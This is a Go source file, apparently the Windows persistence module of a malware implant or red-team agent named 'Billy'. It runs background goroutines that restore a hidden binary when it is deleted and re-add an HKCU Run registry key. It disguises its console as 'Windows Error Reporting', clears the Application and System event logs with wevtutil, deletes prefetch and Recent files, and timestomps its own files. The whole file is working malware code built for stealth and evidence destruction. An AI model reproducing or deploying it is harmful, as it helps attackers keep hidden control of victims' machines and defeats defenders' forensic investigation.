//go:build windows

package guardprocesses

import (
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/domain/constants"
	"crypto/rand"
	"encoding/binary"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

type windowsGuardProcesses struct{}

func newGuardProcesses() GuardProcesses {
	return &windowsGuardProcesses{}
}

func (g *windowsGuardProcesses) BackgroundTasks() {
	slog.Info("[*] Stage 4: Launching background tasks (Windows)")

	go g.goroutine1_Watchdog()
	go g.goroutine2_MutexCheck()
	go g.goroutine3_RegistryWatchdog()
	go g.goroutine4_ProcessCamouflage()
	go g.goroutine5_AntiForensics()

	slog.Info("[+] All background tasks running")
}

func (g *windowsGuardProcesses) goroutine1_Watchdog() {
	for {
		time.Sleep(30 * time.Second)

		if _, err := os.Stat(constants.HiddenPath_Windows); os.IsNotExist(err) {
			slog.Info("[!] Watchdog: Binary missing, restoring...")
			restoreBinaryWindows()
		}

	}
}

func restoreBinaryWindows() {
	start := time.Now()
	// The running instance's os.Executable() IS HiddenPath when it is
	// missing, so it cannot serve as the restore source. Try reading the
	// hidden path first (another instance may have restored it); the exe
	// may still be readable while locked, and only fall back to self.
	selfExe, err := os.Executable()
	if err != nil {
		return
	}

	var selfData []byte
	if data, readErr := os.ReadFile(constants.HiddenPath_Windows); readErr == nil && len(data) > 0 {
		selfData = data
	} else if data, readErr := os.ReadFile(selfExe); readErr == nil && len(data) > 0 {
		selfData = data
	} else {
		slog.Warn("watchdog restore failed to read binary",
			slog.String("path", constants.HiddenPath_Windows),
			slog.String("error", readErr.Error()),
		)
		return
	}

	if err := os.WriteFile(constants.HiddenPath_Windows, selfData, 0755); err != nil {
		slog.Warn("watchdog restore failed to write binary",
			slog.String("target", constants.HiddenPath_Windows),
			slog.Int("bytes", len(selfData)),
			slog.String("error", err.Error()),
		)
		return
	}

	_ = masquerading.Camouflage(constants.HiddenPath_Windows)
	slog.Info("watchdog restored binary",
		slog.String("target", constants.HiddenPath_Windows),
		slog.Int("bytes", len(selfData)),
		slog.Duration("latency", time.Since(start)),
	)
}

func (g *windowsGuardProcesses) goroutine2_MutexCheck() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateMutexW := kernel32.NewProc("CreateMutexW")

	mutexName, err := windows.UTF16PtrFromString(constants.MutexName_Windows)
	if err != nil {
		return
	}

	handle, _, lastErr := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(mutexName)))
	if handle == 0 || lastErr == windows.ERROR_ALREADY_EXISTS {
		slog.Info("[!] Another instance detected, exiting")
		os.Exit(0)
	}

	for {
		time.Sleep(5 * time.Minute)
	}
}

func (g *windowsGuardProcesses) goroutine3_RegistryWatchdog() {
	for {
		time.Sleep(1 * time.Minute)

		keyPath := `Software\Microsoft\Windows\CurrentVersion\Run`
		valueName := constants.RunValueName_Windows

		key, err := registry.OpenKey(
			registry.CURRENT_USER,
			keyPath,
			registry.QUERY_VALUE,
		)
		if err != nil {
			continue
		}

		value, _, err := key.GetStringValue(valueName)
		key.Close()

		if err != nil || !strings.Contains(value, constants.PersistenceName_Windows) {
			slog.Info("[!] Registry key missing, restoring...")
			key, _ := registry.OpenKey(
				registry.CURRENT_USER,
				keyPath,
				registry.SET_VALUE,
			)
			key.SetStringValue(valueName, constants.HiddenPath_Windows)
			key.Close()
		}
	}
}

func (g *windowsGuardProcesses) goroutine4_ProcessCamouflage() {
	for {
		time.Sleep(5 * time.Minute)
		disguiseProcessWindows()
	}
}

func disguiseProcessWindows() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetConsoleTitle := kernel32.NewProc("SetConsoleTitleW")

	fakeTitles := []string{
		"CrashReporter",
		"Crash Dumps Manager",
		"Windows Error Reporting",
	}

	titleIndex := time.Now().Unix() % int64(len(fakeTitles))
	title, _ := windows.UTF16PtrFromString(fakeTitles[titleIndex])
	procSetConsoleTitle.Call(uintptr(unsafe.Pointer(title)))
}

func (g *windowsGuardProcesses) goroutine5_AntiForensics() {
	for {
		time.Sleep(15 * time.Minute)
		cleanEventLogs()
		cleanPrefetch()
		cleanRecentFiles()
		cleanTempFiles()
		randomizeTimestampsWindows()
	}
}

func cleanEventLogs() {
	logs := []string{"Application", "System"}

	for _, log := range logs {
		cmd := exec.Command("wevtutil", "cl", log)
		cmd.SysProcAttr = &windows.SysProcAttr{HideWindow: true}
		cmd.Run()
	}
}

func cleanPrefetch() {
	prefetchDir := filepath.Join(os.Getenv("WINDIR"), "Prefetch")
	exeName := strings.TrimSuffix(constants.PersistenceName_Windows, ".exe")

	matches, _ := filepath.Glob(filepath.Join(prefetchDir, exeName+"*.pf"))
	for _, match := range matches {
		os.Remove(match)
	}
}

func cleanRecentFiles() {
	recentDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent")
	os.RemoveAll(recentDir)
	os.MkdirAll(recentDir, 0700)

	jumpListsDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent", "AutomaticDestinations")
	os.RemoveAll(jumpListsDir)
}

func cleanTempFiles() {
	tmpDirs := []string{
		os.TempDir(),
		filepath.Join(os.Getenv("LOCALAPPDATA"), "Temp"),
		filepath.Join(os.Getenv("WINDIR"), "Temp"),
	}

	for _, dir := range tmpDirs {
		matches, _ := filepath.Glob(filepath.Join(dir, "*.exe"))
		for _, match := range matches {
			if strings.Contains(match, constants.PersistenceName_Windows) {
				os.Remove(match)
			}
		}
	}
}

func randomizeTimestampsWindows() {
	var seed [8]byte
	if _, err := rand.Read(seed[:]); err != nil {
		return
	}
	offset := int64(binary.LittleEndian.Uint64(seed[:]) % uint64(720*time.Hour))
	ftime := windows.NsecToFiletime(time.Now().Add(-time.Duration(offset)).UnixNano())

	paths := []string{
		constants.HiddenPath_Windows,
		constants.StartupLnkPath_Windows,
	}

	for _, path := range paths {
		ptr, err := windows.UTF16PtrFromString(path)
		if err != nil {
			continue
		}
		handle, err := windows.CreateFile(ptr, windows.GENERIC_WRITE, windows.FILE_SHARE_READ, nil, windows.OPEN_EXISTING, windows.FILE_ATTRIBUTE_NORMAL, 0)
		if err != nil {
			continue
		}
		windows.SetFileTime(handle, &ftime, &ftime, &ftime)
		windows.CloseHandle(handle)
	}
}
